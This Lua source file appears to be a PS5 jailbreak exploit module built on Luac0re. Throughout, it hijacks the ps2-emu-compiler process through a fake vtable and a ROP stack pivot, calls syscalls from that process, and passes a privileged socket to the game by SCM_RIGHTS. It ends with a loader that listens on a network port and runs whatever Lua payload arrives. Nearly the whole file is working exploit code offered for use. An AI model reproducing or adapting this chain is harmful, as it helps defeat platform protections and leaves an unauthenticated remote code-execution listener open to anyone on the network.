-- Based on original code by gezine (Luac0re: https://github.com/Gezine/Luac0re), modified.
-- door1.lua — code-exec in the 0x40 process (ps2-emu-compiler) via cmd 0x215 + remote Lua loader.
-- jit_init(): arms the VU0 obj and triggers method70 -> PIVOT -> persistent spin-loop in the 0x40 + fd-pass setup.
-- jit_run()/jit_sc(): producer/consumer that drives calls/syscalls in the 0x40 and reads back the return value.
-- remote_lua_loader(port): AF_INET socket created in the 0x40 (cred) + fd-pass to the eboot, bind/listen/accept, run_lua_buffer.
require "global"
require "memory"
require "rop"
require "syscall"

function jit_run(builder)
    local comp, CALL, SPIN, RES, CNT = J_COMP, J_CALL, J_SPIN, J_RES, J_CNT
    local cj = 0
    local function cc(v)
        write64(CALL + cj * 8, v);
        cj = cj + 1
    end
    builder(cc)
    cc(comp + C_PRDI_PRBP);
    cc(RES);
    cc(0);
    cc(comp + C_WRDI)
    cc(comp + C_PRDI_PRBP);
    cc(SPIN + 8);
    cc(0)
    cc(comp + C_PRAX);
    cc(SPIN);
    cc(comp + C_WRDI)
    cc(comp + C_PRAX);
    cc(CNT);
    cc(comp + C_POPRSPDEREF);
    cc(SPIN)
    write64(RES, 0);
    write64(SPIN + 8, CALL)
    while read64(SPIN + 8) ~= SPIN do call_rop(J_USLEEP, 0, 20000) end -- waits for the re-park (including a blocking accept)
    return read64(RES)
end

function jit_sc(num, a1, a2, a3)
    local comp = J_COMP
    return jit_run(function(cc)
        cc(comp + 0x78);
        cc(a3 or 0);
        cc(0) -- rsi=a3
        cc(comp + 0x867de) -- rdx=rsi=a3
        cc(comp + 0x78);
        cc(a2 or 0);
        cc(0) -- rsi=a2
        cc(comp + C_PRDI_PRBP);
        cc(a1 or 0);
        cc(0) -- rdi=a1
        cc(comp + C_PRAX);
        cc(num) -- rax=num
        cc(J_STUB) -- syscall
    end) & 0xFFFFFFFF
end

function jit_init()
    local comp = read64(D3SHM) - COMP_FROM_D3
    J_COMP = comp
    J_SPIN = FAKE_RSP + 0x100
    J_CALL = FAKE_RSP + 0x200
    J_RES = BRIDGE + 0x504100
    J_CNT = BRIDGE + 0x504000
    J_USLEEP = read64(EBOOT_BASE + 0xCD18B0)
    local WAKE1 = read64(EBOOT_BASE + 0xD09E5C) & 0xFFFFFFFF

    write64(FAKEVT + 0x70, comp + C_PIVOT1)
    write64(FAKEVT + 0x48, comp + C_PIVOT1)
    write64(FAKEVT + 0x38, comp + C_PIVOT2)
    write64(FAKEVT - 0x4f, comp + C_POPRSPDEREF)
    write64(FAKEVT + 0x60, comp + 0x8fa0)
    write64(J_SPIN, comp + C_POPRSPDEREF)
    write64(J_SPIN + 8, J_SPIN)
    write64(J_CNT, 1)

    local ci = 0
    local function pc(v)
        write64(FAKE_RSP + ci * 8, v);
        ci = ci + 1
    end
    pc(comp + C_PRAX);
    pc(J_CNT)
    pc(comp + C_POPRSPDEREF);
    pc(J_SPIN)

    local I0 = 0x1400090
    local I98 = (0x5000240 + 0x98) >> 2
    local flo, fhi = FAKEVT & 0xFFFFFFFF, FAKEVT >> 32
    local rlo, rhi = FAKE_RSP & 0xFFFFFFFF, FAKE_RSP >> 32

    write64(DOOR1 + D1_S3, 0);
    write64(DOOR1 + D1_JVT, 0);
    write64(DOOR1 + D1_S1, 0)
    write64(DOOR1 + D1_S2B, 0);
    write64(DOOR1 + D1_RDI, 0);
    write64(DOOR1 + D1_S2, 0)
    write64(DOOR1 + D1_NIT, (I0 << 32) | 4)
    write64(DOOR1 + 0x413c, ((I0 + 1) << 32) | flo)
    write64(DOOR1 + 0x4144, (I98 << 32) | fhi)
    write64(DOOR1 + 0x414c, ((I98 + 1) << 32) | rlo)
    write64(DOOR1 + 0x4154, rhi)
    write64(DOOR1 + D1_TRIG, (0x215 << 32) | 1)
    syscall.write(WAKE1, "1", 1)
    call_rop(J_USLEEP, 0, 100000)
    write64(DOOR1 + D1_S3, 0);
    write64(DOOR1 + D1_S1, 0)
    write64(DOOR1 + D1_S2B, 0);
    write64(DOOR1 + D1_RDI, 0);
    write64(DOOR1 + D1_S2, 0)
    write64(DOOR1 + D1_NIT, 2)
    write64(DOOR1 + 0x413c, (1 << 32) | 0)
    write64(DOOR1 + D1_JVT, 1)
    write64(DOOR1 + D1_TRIG, (0x215 << 32) | 1)
    syscall.write(WAKE1, "1", 1)
    call_rop(J_USLEEP, 0, 150000)

    -- syscall stub = getpid_addr + 7
    local getpid = jit_run(function(cc)
        cc(comp + C_PRAX);
        cc(comp + GOT_GETPID - 0x4960);
        cc(comp + C_MOVRAXDEREF)
    end)
    J_STUB = getpid + 7
    -- fd-pass setup: bridge socket ORG_JIT_SOCK(compiler fd 3) <-> ORG_MAIN_SOCK(eboot WAKE1 fd 13)
    ORG_JIT_SOCK = 3
    ORG_MAIN_SOCK = read64(EBOOT_BASE + 0xD09E5C) & 0xFFFFFFFF
    scePthreadCancel(read64(EBOOT_BASE + 0xd09e50)) -- "Runtime Bridge Listener": frees fd 13 for our recv_fd
    return getpid
end

-- creates an AF_INET socket in the 0x40 (cred) and passes it to the eboot via SCM_RIGHTS (fd-pass) -> returns the eboot fd
function jit_create_inet(domain, stype, proto)
    domain = domain or 2;
    stype = stype or 1;
    proto = proto or 0 -- default AF_INET, SOCK_STREAM
    local CTRL = BRIDGE + 0x504300;
    local DATA = BRIDGE + 0x504340;
    local IOV = BRIDGE + 0x504350;
    local MSG = BRIDGE + 0x504380
    local cfd = jit_sc(97, domain, stype, proto) -- socket(domain, type, proto) in the 0x40
    if (cfd & 0x80000000) ~= 0 then return -1 end
    write64(CTRL + 0x00, 0x0000ffff00000014) -- cmsg_len=0x14, cmsg_level=SOL_SOCKET
    write64(CTRL + 0x08, 1) -- cmsg_type=SCM_RIGHTS
    write64(CTRL + 0x10, cfd) -- the fd
    write64(DATA, 0)
    write64(IOV + 0x00, DATA);
    write64(IOV + 0x08, 1)
    write64(MSG + 0x00, 0);
    write64(MSG + 0x08, 0);
    write64(MSG + 0x10, IOV)
    write64(MSG + 0x18, 1);
    write64(MSG + 0x20, CTRL);
    write64(MSG + 0x28, 20)
    jit_sc(28, ORG_JIT_SOCK, MSG, 0) -- sendmsg(fd 3, MSG, 0) in the 0x40
    return call_rop(EBOOT_BASE + 0x657b0, 0, ORG_MAIN_SOCK) & 0xFFFFFFFF -- recv_fd(WAKE1) in the eboot
end

-- remote lua loader: socket(AF_INET) via fd-pass from the 0x40, bind/listen/accept/read EBOOT-native, run_lua_buffer
function remote_lua_loader(port)
    local efd = jit_create_inet()
    send_notification("loader: efd (socket passed to the eboot) = " ..
                          tostring(efd))
    if (efd & 0x80000000) ~= 0 then
        send_notification("create_socket/fd-pass failed");
        return
    end

    local saddr = malloc(16);
    local alen = malloc(8);
    local maxsize = 500 * 1024;
    local pbuf = malloc(maxsize)
    write8(saddr + 1, 2) -- AF_INET
    write16(saddr + 2, ((port << 8) | (port >> 8)) & 0xFFFF) -- htons(port)
    write32(saddr + 4, 0) -- INADDR_ANY
    local bret = syscall.bind(efd, saddr, 16)
    local lret = syscall.listen(efd, 3)
    send_notification(string.format("loader: bind=%d listen=%d", bret, lret))
    if bret < 0 or lret < 0 then
        send_notification("bind/listen error: " .. get_error_string());
        return
    end

    local ip = get_current_ip()
    show_dialog(string.format(
                    "UltraC0re for Jak X by matem6\nPlatform: %s\nFW: %s\nTitle ID: %s\nListening: %s:%d",
                    PLATFORM or "PS5", FW_VERSION or "?", TITLE_ID or "?",
                    ip or "?", port))

    while true do
        write32(alen, 16)
        local cfd = syscall.accept(efd, saddr, alen)
        if cfd >= 0 then
            local total = 0
            while total < maxsize do
                local n = syscall.read(cfd, pbuf + total, maxsize - total)
                if n <= 0 then break end
                total = total + n
            end
            syscall.close(cfd)
            if total > 0 then
                send_notification("Running payload...")
                run_lua_buffer(read_buffer(pbuf, total))
            end
        end
    end
end
